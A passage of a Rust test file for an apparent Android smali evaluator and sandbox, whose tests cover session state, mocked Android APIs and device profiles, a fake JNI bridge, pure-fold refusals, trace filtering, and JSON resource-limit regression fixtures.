    const-string v2, "missing"
    invoke-interface {v0, v1, v2}, Landroid/content/SharedPreferences;->getString(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v1
    const-string v2, "count"
    const/4 v3, -0x1
    invoke-interface {v0, v2, v3}, Landroid/content/SharedPreferences;->getInt(Ljava/lang/String;I)I
    move-result v0

    new-instance v2, Ljava/lang/StringBuilder;
    invoke-direct {v2}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, ":"
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    sget v3, Ltest/SessionState;->counter:I
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    sget v3, Ltest/SessionState;->clinitRuns:I
    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w12a_sandbox_session_persists_statics_and_shared_preferences_across_calls() {
    with_smali(&[("SessionState.smali", W12A_SESSION_SMALI)], |p| {
        let lift = lift_fn(p);
        let m_bump = find_method(
            p,
            "Ltest/SessionState;",
            "bumpAndSave",
            "(Landroid/content/Context;Ljava/lang/String;)I",
        );
        let m_read = find_method(
            p,
            "Ltest/SessionState;",
            "readBack",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let ctx_arg = || WireValue::Unknown {
            ty: "Landroid/content/Context;".into(),
            receiver: false,
        };

        let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default());

        // Call 1: <clinit> sets counter=10, clinitRuns=1; bumpAndSave adds 5 -> 15 and writes prefs.
        let r1 = sess.call(&base_req(
            m_bump,
            vec![ctx_arg(), WireValue::string("alpha")],
        ));
        assert_eq!(r1.response.status, EvalStatus::Returned, "{r1:?}");
        assert_eq!(r1.response.value, Some(WireValue::Int(15)));

        // Call 2: <clinit> must NOT re-run; counter starts at 15 -> 20, prefs updated to "beta".
        let r2 = sess.call(&base_req(
            m_bump,
            vec![ctx_arg(), WireValue::string("beta")],
        ));
        assert_eq!(r2.response.status, EvalStatus::Returned, "{r2:?}");
        assert_eq!(r2.response.value, Some(WireValue::Int(20)));

        // Call 3: readBack observes persisted prefs ("beta", 20), counter=20, and clinitRuns=1.
        let r3 = sess.call(&base_req(m_read, vec![ctx_arg()]));
        assert_eq!(r3.response.status, EvalStatus::Returned, "{r3:?}");
        assert_eq!(
            wire_text(r3.response.value.as_ref().unwrap()),
            "beta:20:20:1"
        );
    })
    .expect("smali test ran");
}

struct RichApkCtx {
    pkg: String,
    ver_name: String,
    ver_code: i64,
    certs: Vec<Vec<u8>>,
}

impl EvalApkContext for RichApkCtx {
    fn package_name(&self) -> Option<&str> {
        Some(&self.pkg)
    }

    fn version_code(&self) -> Option<i64> {
        Some(self.ver_code)
    }

    fn version_name(&self) -> Option<&str> {
        Some(&self.ver_name)
    }

    fn signing_certs(&self) -> Vec<Vec<u8>> {
        self.certs.clone()
    }

    fn string_resource(&self, res_id: u32) -> Option<String> {
        (res_id == 0x7f01_0001).then(|| "app_label".to_owned())
    }

    fn read_asset(&self, _path: &str) -> Option<Vec<u8>> {
        None
    }
}

const W12A_ANDROID_MODELS_SMALI: &str = r#".class public Ltest/AndroidModels;
.super Ljava/lang/Object;

.method public static inspectAll(Landroid/content/Context;)Ljava/lang/String;
    .registers 9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    # 1. Build & Build$VERSION
    sget-object v1, Landroid/os/Build;->MODEL:Ljava/lang/String;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    sget v2, Landroid/os/Build$VERSION;->SDK_INT:I
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 2. Settings$Secure.getString(..., "android_id")
    invoke-virtual {p0}, Landroid/content/Context;->getContentResolver()Landroid/content/ContentResolver;
    move-result-object v2
    const-string v3, "android_id"
    invoke-static {v2, v3}, Landroid/provider/Settings$Secure;->getString(Landroid/content/ContentResolver;Ljava/lang/String;)Ljava/lang/String;
    move-result-object v2
    invoke-virtual {v0, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 3. PackageManager.getPackageInfo -> versionName, versionCode, signatures[0].toCharsString() + toByteArray().length + hashCode()
    invoke-virtual {p0}, Landroid/content/Context;->getPackageManager()Landroid/content/pm/PackageManager;
    move-result-object v2
    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v3
    const/16 v4, 0x40
    invoke-virtual {v2, v3, v4}, Landroid/content/pm/PackageManager;->getPackageInfo(Ljava/lang/String;I)Landroid/content/pm/PackageInfo;
    move-result-object v2
    iget-object v3, v2, Landroid/content/pm/PackageInfo;->versionName:Ljava/lang/String;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v3, "/"
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget v4, v2, Landroid/content/pm/PackageInfo;->versionCode:I
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    iget-object v2, v2, Landroid/content/pm/PackageInfo;->signatures:[Landroid/content/pm/Signature;
    const/4 v4, 0x0
    aget-object v2, v2, v4
    invoke-virtual {v2}, Landroid/content/pm/Signature;->toCharsString()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Landroid/content/pm/Signature;->toByteArray()[B
    move-result-object v5
    array-length v5, v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 4. JSONObject & JSONArray
    new-instance v2, Lorg/json/JSONObject;
    const-string v5, "{\"host\":\"api.test\",\"nums\":[10,20]}"
    invoke-direct {v2, v5}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V
    const-string v5, "ok"
    const/4 v6, 0x1
    invoke-virtual {v2, v5, v6}, Lorg/json/JSONObject;->put(Ljava/lang/String;Z)Lorg/json/JSONObject;
    const-string v5, "host"
    invoke-virtual {v2, v5}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "nums"
    invoke-virtual {v2, v5}, Lorg/json/JSONObject;->getJSONArray(Ljava/lang/String;)Lorg/json/JSONArray;
    move-result-object v5
    invoke-virtual {v5, v6}, Lorg/json/JSONArray;->getInt(I)I
    move-result v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 5. Uri.parse + getHost + getPath + getQueryParameter
    const-string v2, "https://example.org:8443/v1/key?token=abc%20123#frag"
    invoke-static {v2}, Landroid/net/Uri;->parse(Ljava/lang/String;)Landroid/net/Uri;
    move-result-object v2
    invoke-virtual {v2}, Landroid/net/Uri;->getHost()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v2}, Landroid/net/Uri;->getLastPathSegment()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v5, "token"
    invoke-virtual {v2, v5}, Landroid/net/Uri;->getQueryParameter(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 6. Bundle + Intent
    new-instance v2, Landroid/os/Bundle;
    invoke-direct {v2}, Landroid/os/Bundle;-><init>()V
    const-string v5, "k"
    const/16 v6, 0x4d
    invoke-virtual {v2, v5, v6}, Landroid/os/Bundle;->putInt(Ljava/lang/String;I)V
    new-instance v6, Landroid/content/Intent;
    const-string v7, "com.acme.ACTION"
    invoke-direct {v6, v7}, Landroid/content/Intent;-><init>(Ljava/lang/String;)V
    invoke-virtual {v6, v2}, Landroid/content/Intent;->putExtras(Landroid/os/Bundle;)Landroid/content/Intent;
    invoke-virtual {v6}, Landroid/content/Intent;->getAction()Ljava/lang/String;
    move-result-object v7
    invoke-virtual {v0, v7}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v6, v5, v4}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I
    move-result v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    # 7. Context.getFilesDir + File(parent, child) + getAbsolutePath + getName + getParentFile
    invoke-virtual {p0}, Landroid/content/Context;->getFilesDir()Ljava/io/File;
    move-result-object v2
    new-instance v4, Ljava/io/File;
    const-string v5, "cfg.json"
    invoke-direct {v4, v2, v5}, Ljava/io/File;-><init>(Ljava/io/File;Ljava/lang/String;)V
    invoke-virtual {v4}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/io/File;->getName()Ljava/lang/String;
    move-result-object v5
    invoke-virtual {v0, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v4}, Ljava/io/File;->getParentFile()Ljava/io/File;
    move-result-object v4
    invoke-virtual {v4}, Ljava/io/File;->getName()Ljava/lang/String;
    move-result-object v4
    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static readBuildModel()Ljava/lang/String;
    .registers 1
    sget-object v0, Landroid/os/Build;->MODEL:Ljava/lang/String;
    return-object v0
.end method

.method public static parseJsonKey()Ljava/lang/String;
    .registers 2
    new-instance v0, Lorg/json/JSONObject;
    const-string v1, "{\"a\":\"b\"}"
    invoke-direct {v0, v1}, Lorg/json/JSONObject;-><init>(Ljava/lang/String;)V
    const-string v1, "a"
    invoke-virtual {v0, v1}, Lorg/json/JSONObject;->getString(Ljava/lang/String;)Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static loadDemoLib()V
    .registers 1
    const-string v0, "demo"
    invoke-static {v0}, Ljava/lang/System;->loadLibrary(Ljava/lang/String;)V
    return-void
.end method

.method public static readPkg(Landroid/content/Context;)Ljava/lang/String;
    .registers 2
    invoke-virtual {p0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w12a_android_models_build_package_info_certs_json_uri_bundle_intent_settings() {
    with_smali(&[("AndroidModels.smali", W12A_ANDROID_MODELS_SMALI)], |p| {
        let lift = lift_fn(p);
        let ctx = RichApkCtx {
            pkg: "com.acme.secure".to_owned(),
            ver_name: "2.5.1".to_owned(),
            ver_code: 205,
            certs: vec![vec![0xDE, 0xAD, 0xBE, 0xEF]],
        };
        let m = find_method(
            p,
            "Ltest/AndroidModels;",
            "inspectAll",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let req = base_req(
            m,
            vec![WireValue::Unknown {
                ty: "Landroid/content/Context;".into(),
                receiver: false,
            }],
        );
        let rep = eval_sandbox_report(
            p,
            &lift,
            None,
            Some(&ctx),
            SandboxRequest::new(req).with_device(DeviceProfile::S24Ultra),
        );
        assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
        let expected = format!(
            "SM-S928B|34|{}|2.5.1/205/deadbeef/4|api.test/20|example.org/key/abc 123|com.acme.ACTION/77|/data/user/0/com.acme.secure/files/cfg.json/cfg.json/files",
            DeviceProfile::S24Ultra.android_id()
        );
        assert_eq!(wire_text(rep.response.value.as_ref().unwrap()), expected);
        assert!(rep.missing_env.is_empty());

        // Explicit user --mock on Build.MODEL overrides the DeviceProfile default!
        let m_model = find_method(
            p,
            "Ltest/AndroidModels;",
            "readBuildModel",
            "()Ljava/lang/String;",
        );
        let mut req_mock = base_req(m_model, vec![]);
        req_mock.mocks.push(EvalMock {
            member: MemberRef::new("Landroid/os/Build;", "MODEL", "Ljava/lang/String;"),
            return_value: WireValue::string("CustomMockPhone"),
        });
        let rep_mock = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(req_mock).with_device(DeviceProfile::Pixel5),
        );
        assert_eq!(rep_mock.response.status, EvalStatus::Returned, "{rep_mock:?}");
        assert_eq!(
            wire_text(rep_mock.response.value.as_ref().unwrap()),
            "CustomMockPhone"
        );
    })
    .expect("smali test ran");
}

const W12A_JNI_CONFIG_SMALI: &str = r".class public Ltest/Config;
.super Ljava/lang/Object;

.field public static seededKey:I

.method static constructor <clinit>()V
    .registers 1
    const/16 v0, 0x2a
    sput v0, Ltest/Config;->seededKey:I
    return-void
.end method

.method public static seed()I
    .registers 1
    sget v0, Ltest/Config;->seededKey:I
    return v0
.end method
";

const W12A_JNI_HELPER_SMALI: &str = r".class public Ltest/Helper;
.super Ljava/lang/Object;

.method public static xor([BI)[B
    .registers 6
    array-length v0, p0
    new-array v1, v0, [B
    const/4 v2, 0x0
    :loop
    if-ge v2, v0, :done
    aget-byte v3, p0, v2
    xor-int/2addr v3, p1
    int-to-byte v3, v3
    aput-byte v3, v1, v2
    add-int/lit8 v2, v2, 0x1
    goto :loop
    :done
    return-object v1
.end method
";

const W12A_JNI_NATIVE_SMALI: &str = r#".class public Ltest/NativeDemo;
.super Ljava/lang/Object;

.method static constructor <clinit>()V
    .registers 1
    const-string v0, "demo"
    invoke-static {v0}, Ljava/lang/System;->loadLibrary(Ljava/lang/String;)V
    return-void
.end method

.method public static native mix([B)[B
.end method

.method public static run([B)[B
    .registers 2
    invoke-static {p0}, Ltest/NativeDemo;->mix([B)[B
    move-result-object v0
    return-object v0
.end method
"#;

#[test]
fn w12a_jni_bridge_host_load_library_call_native_and_reentrant_dex_callback() {
    struct FakeRunidbgBridge {
        loaded: std::cell::RefCell<Vec<String>>,
        on_load_seed: std::cell::Cell<i32>,
        diags: std::cell::RefCell<Vec<MissingEnv>>,
    }

    impl JniBridgeHost for FakeRunidbgBridge {
        fn load_library(
            &self,
            name_or_path: &str,
            _is_path: bool,
            vm: &mut dyn JniVmView,
        ) -> Result<(), Refusal> {
            self.loaded.borrow_mut().push(name_or_path.to_owned());
            assert!(vm.has_class("Ltest/Config;"));
            assert!(vm.has_class("test.Helper"));
            // Simulate JNI_OnLoad calling back into live DEX Config.seed()!
            let seed_val = vm.call_method("Ltest/Config;", "seed", "()I", true, &[])?;
            if let Some(WireValue::Int(k)) = seed_val {
                self.on_load_seed.set(k);
            }
            // Also mutate Config.seededKey via JniVmView::set_field and read it back via get_field!
            vm.set_field(
                "Ltest/Config;",
                "seededKey",
                "I",
                true,
                None,
                &WireValue::Int(self.on_load_seed.get() + 1),
            )?;
            let read_back = vm.get_field("Ltest/Config;", "seededKey", "I", true, None)?;
            assert_eq!(read_back, WireValue::Int(43));
            Ok(())
        }

        fn call_native(
            &self,
            call: &NativeCall,
            vm: &mut dyn JniVmView,
        ) -> Result<Option<WireValue>, Refusal> {
            if call.class == "Ltest/NativeDemo;"
                && call.name == "mix"
                && call.descriptor == "([B)[B"
            {
                let input = call.args[0].clone();
                let key = WireValue::Int(self.on_load_seed.get());
                // Re-entrantly invoke DEX Helper.xor(byte[], int) on the live Evaluator!
                return vm.call_method("Ltest/Helper;", "xor", "([BI)[B", true, &[input, key]);
            }
            Err(Refusal::new(Reason::Unmodelled, "unexpected native call"))
        }

        fn take_diagnostics(&self) -> Vec<MissingEnv> {
            std::mem::take(&mut *self.diags.borrow_mut())
        }
    }

    with_smali(
        &[
            ("Config.smali", W12A_JNI_CONFIG_SMALI),
            ("Helper.smali", W12A_JNI_HELPER_SMALI),
            ("NativeDemo.smali", W12A_JNI_NATIVE_SMALI),
        ],
        |p| {
            let lift = lift_fn(p);
            let m_run = find_method(p, "Ltest/NativeDemo;", "run", "([B)[B");
            let input_bytes: Vec<i8> = vec![0x01, 0x02, 0x03, 0x7F];
            let expected_bytes: Vec<i8> = input_bytes.iter().map(|&b| b ^ 0x2A).collect();

            let bridge = FakeRunidbgBridge {
                loaded: std::cell::RefCell::new(Vec::new()),
                on_load_seed: std::cell::Cell::new(0),
                diags: std::cell::RefCell::new(Vec::new()),
            };
            let mut sess = SandboxSession::new(p, &lift, None, None, SandboxPolicy::default())
                .with_jni_bridge(&bridge);

            let rep = sess.call(&base_req(
                m_run,
                vec![WireValue::Array(WireArray::Byte(input_bytes))],
            ));
            assert_eq!(rep.response.status, EvalStatus::Returned, "{rep:?}");
            assert_eq!(
                rep.response.value,
                Some(WireValue::Array(WireArray::Byte(expected_bytes)))
            );
            assert!(
                sess.loaded_libraries()
                    .is_some_and(|libs| libs.contains("demo"))
            );
            drop(sess);
            assert_eq!(*bridge.loaded.borrow(), vec!["demo".to_owned()]);
            assert_eq!(bridge.on_load_seed.get(), 42);

            // Without a JniBridgeHost, System.loadLibrary refuses cleanly and records MissingEnv.
            let rep_no_bridge = eval_sandbox_report(
                p,
                &lift,
                None,
                None,
                SandboxRequest::new(base_req(
                    m_run,
                    vec![WireValue::Array(WireArray::Byte(vec![1, 2]))],
                )),
            );
            assert_eq!(rep_no_bridge.response.status, EvalStatus::Refused);
            assert!(rep_no_bridge.missing_env.iter().any(|e| {
                e.kind == MissingEnvKind::NativeMethod
                    && e.class == "Ljava/lang/System;"
                    && e.name == "loadLibrary"
            }));
        },
    )
    .expect("smali test ran");
}

#[test]
fn w12a_pure_fold_isolation_for_android_sandbox_models_and_load_library() {
    with_smali(&[("AndroidModels.smali", W12A_ANDROID_MODELS_SMALI)], |p| {
        let lift = lift_fn(p);
        let facts = EvalFacts::new();
        let opts = DeobfOptions::default();
        let mut ev = Evaluator::new(EvalCx {
            program: p,
            facts: &facts,
            opts: &opts,
            lift: &lift,
        });

        // 1. Build.MODEL must NOT fold to a concrete device string in PureFold (remains opaque/unrepresentable).
        let m_build = find_method(
            p,
            "Ltest/AndroidModels;",
            "readBuildModel",
            "()Ljava/lang/String;",
        );
        let pf_build = ev.call(
            &RootCall {
                site: m_build,
                kind: InvokeKind::Static,
                method: m_build,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        assert!(
            !matches!(pf_build.result, Ok(Returned::Value { .. })),
            "PureFold must NEVER fold Build.MODEL to a concrete value, got {:?}",
            pf_build.result
        );

        // 2. new JSONObject(...) must refuse in PureFold.
        let m_json = find_method(
            p,
            "Ltest/AndroidModels;",
            "parseJsonKey",
            "()Ljava/lang/String;",
        );
        let pf_json = ev.call(
            &RootCall {
                site: m_json,
                kind: InvokeKind::Static,
                method: m_json,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        assert!(
            pf_json.result.is_err(),
            "PureFold must refuse JSONObject, got {:?}",
            pf_json.result
        );

        // 3. System.loadLibrary must refuse in PureFold.
        let m_load = find_method(p, "Ltest/AndroidModels;", "loadDemoLib", "()V");
        let pf_load = ev.call(
            &RootCall {
                site: m_load,
                kind: InvokeKind::Static,
                method: m_load,
                args: vec![],
            },
            &mut Fuel::new(200_000),
        );
        assert!(
            pf_load.result.is_err(),
            "PureFold must refuse System.loadLibrary, got {:?}",
            pf_load.result
        );

        // 4. Context.getPackageName must refuse in PureFold.
        let m_pkg = find_method(
            p,
            "Ltest/AndroidModels;",
            "readPkg",
            "(Landroid/content/Context;)Ljava/lang/String;",
        );
        let pf_pkg = ev.call(
            &RootCall {
                site: m_pkg,
                kind: InvokeKind::Static,
                method: m_pkg,
                args: vec![CallArg::opaque("Landroid/content/Context;")],
            },
            &mut Fuel::new(200_000),
        );
        assert!(
            pf_pkg.result.is_err(),
            "PureFold must refuse Context.getPackageName, got {:?}",
            pf_pkg.result
        );
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 12C: Unlimited trace_limit & pre-buffer trace filtering
// =========================================================================

const TRACE_FILTER_SMALI: &str = r".class public Ltest/TraceFilter;
.super Ljava/lang/Object;

.method public static progA(I)I
    .registers 2
    add-int/lit8 v0, p0, 0x1
    return v0
.end method

.method public static progB(I)I
    .registers 2
    add-int/lit8 v0, p0, 0x2
    return v0
.end method

.method public static progNoise(I)I
    .registers 2
    add-int/lit8 v0, p0, 0x3
    return v0
.end method

.method public static jdkLoopThenProgram(I)I
    .registers 5
    const/4 v0, 0x0
    const/4 v1, 0x0
    :loop
    if-ge v1, p0, :after
    neg-int v2, v1
    invoke-static {v2}, Ljava/lang/Math;->abs(I)I
    move-result v2
    add-int/2addr v0, v2
    add-int/lit8 v1, v1, 0x1
    goto :loop
    :after
    invoke-static {v0}, Ltest/TraceFilter;->progA(I)I
    move-result v0
    invoke-static {v0}, Ltest/TraceFilter;->progNoise(I)I
    move-result v0
    invoke-static {v0}, Ltest/TraceFilter;->progB(I)I
    move-result v0
    return v0
.end method
";

#[test]
fn w12c_trace_unlimited_and_pre_buffer_filtering() {
    with_smali(&[("TraceFilter.smali", TRACE_FILTER_SMALI)], |p| {
        let lift = lift_fn(p);
        let m_run = find_method(p, "Ltest/TraceFilter;", "jdkLoopThenProgram", "(I)I");

        let mut req = base_req(m_run, vec![WireValue::Int(600)]);
        req.max_fuel = 1_000_000;
        req.trace_calls = true;

        // 1. Unlimited (`limit: None`) records all 1 root + 600 Math.abs + 3 program calls = 604 (> 512).
        let rep_unlimited = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(req.clone()).with_trace(TraceConfig {
                limit: None,
                program_only: false,
                include: Vec::new(),
                exclude: Vec::new(),
            }),
        );
        assert_eq!(
            rep_unlimited.response.status,
            EvalStatus::Returned,
            "{rep_unlimited:?}"
        );
        assert_eq!(rep_unlimited.response.trace.len(), 604);
        assert_eq!(&*rep_unlimited.response.trace[0].args_summary, "600");
        assert_eq!(
            &*rep_unlimited.response.trace[1].method,
            "Ljava/lang/Math;->abs(I)I"
        );
        assert_eq!(&*rep_unlimited.response.trace[1].args_summary, "0");

        // 2. `program_only: true` with tiny `limit: Some(5)` skips all 600 JDK calls BEFORE
        //    consuming the 5-slot buffer, capturing root + all 3 program calls (4 entries).
        let rep_prog = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(req.clone()).with_trace(TraceConfig {
                limit: Some(5),
                program_only: true,
                include: Vec::new(),
                exclude: Vec::new(),
            }),
        );
        assert_eq!(rep_prog.response.status, EvalStatus::Returned);
        let prog_methods: Vec<&str> = rep_prog
            .response
            .trace
            .iter()
            .map(|e| e.method.as_ref())
            .collect();
        assert_eq!(
            prog_methods,
            vec![
                "Ltest/TraceFilter;->jdkLoopThenProgram(I)I",
                "Ltest/TraceFilter;->progA(I)I",
                "Ltest/TraceFilter;->progNoise(I)I",
                "Ltest/TraceFilter;->progB(I)I",
            ]
        );

        // 3. `include` (matching dotted class name) + `exclude` (winning over `include`) filter
        //    BEFORE consuming `limit: Some(5)`.
        let rep_inc_exc = eval_sandbox_report(
            p,
            &lift,
            None,
            None,
            SandboxRequest::new(req).with_trace(TraceConfig {
                limit: Some(5),
                program_only: false,
                include: vec!["test.TraceFilter.prog".to_owned()],
                exclude: vec!["progNoise".to_owned()],
            }),
        );
        assert_eq!(rep_inc_exc.response.status, EvalStatus::Returned);
        let inc_exc_methods: Vec<&str> = rep_inc_exc
            .response
            .trace
            .iter()
            .map(|e| e.method.as_ref())
            .collect();
        assert_eq!(
            inc_exc_methods,
            vec![
                "Ltest/TraceFilter;->progA(I)I",
                "Ltest/TraceFilter;->progB(I)I",
            ]
        );
    })
    .expect("smali test ran");
}

// =========================================================================
// Wave 12 Blind-Review Regression Tests
// =========================================================================

const W12_FIX_JSON_AND_PREFS_SMALI: &str = r#".class public Ltest/W12FixAndroid;
.super Ljava/lang/Object;

.method public static jsonCloneBomb()Ljava/lang/String;
    .registers 5
    new-instance v0, Lorg/json/JSONObject;
    invoke-direct {v0}, Lorg/json/JSONObject;-><init>()V
    const-string v1, "k"
    const-string v2, "v"
    invoke-virtual {v0, v1, v2}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;
    const/4 v1, 0x0
    const/16 v2, 0x1e
    :loop
    if-ge v1, v2, :done
    new-instance v3, Lorg/json/JSONObject;
    invoke-direct {v3}, Lorg/json/JSONObject;-><init>()V
    const-string v4, "a"
    invoke-virtual {v3, v4, v0}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;
    const-string v4, "b"
    invoke-virtual {v3, v4, v0}, Lorg/json/JSONObject;->put(Ljava/lang/String;Ljava/lang/Object;)Lorg/json/JSONObject;
    move-object v0, v3
    add-int/lit8 v1, v1, 0x1
    goto :loop
    :done
    invoke-virtual {v0}, Lorg/json/JSONObject;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static jsonArrayResizeBomb()I
    .registers 3
    new-instance v0, Lorg/json/JSONArray;
    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V
    const/high16 v1, 0x10000
    const/4 v2, 0x1
    invoke-virtual {v0, v1, v2}, Lorg/json/JSONArray;->put(II)Lorg/json/JSONArray;
    invoke-virtual {v0}, Lorg/json/JSONArray;->length()I
    move-result v0
    return v0
.end method

.method public static jsonArrayExtraOverloads()Ljava/lang/String;
    .registers 9
    new-instance v0, Lorg/json/JSONArray;
    invoke-direct {v0}, Lorg/json/JSONArray;-><init>()V
    const/4 v1, 0x0
    const-wide v2, 0x400c000000000000L    # 3.5
    invoke-virtual {v0, v1, v2, v3}, Lorg/json/JSONArray;->put(ID)Lorg/json/JSONArray;
    const/4 v1, 0x1
    const/4 v4, 0x1
    invoke-virtual {v0, v1, v4}, Lorg/json/JSONArray;->put(IZ)Lorg/json/JSONArray;

    const/4 v1, 0x0
    const-wide v2, 0x3ff0000000000000L    # 1.0
    invoke-virtual {v0, v1, v2, v3}, Lorg/json/JSONArray;->optDouble(ID)D
    move-result-wide v2
    const/4 v1, 0x5
    const-wide v4, 0x4023000000000000L    # 9.5
    invoke-virtual {v0, v1, v4, v5}, Lorg/json/JSONArray;->optDouble(ID)D
    move-result-wide v4

    const-wide v6, 0x4024000000000000L    # 10.0
    mul-double/2addr v2, v6
    double-to-int v2, v2
    mul-double/2addr v4, v6
    double-to-int v4, v4

    new-instance v6, Ljava/lang/StringBuilder;
    invoke-direct {v6}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v6, v2}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;
    const-string v1, "|"
    invoke-virtual {v6, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
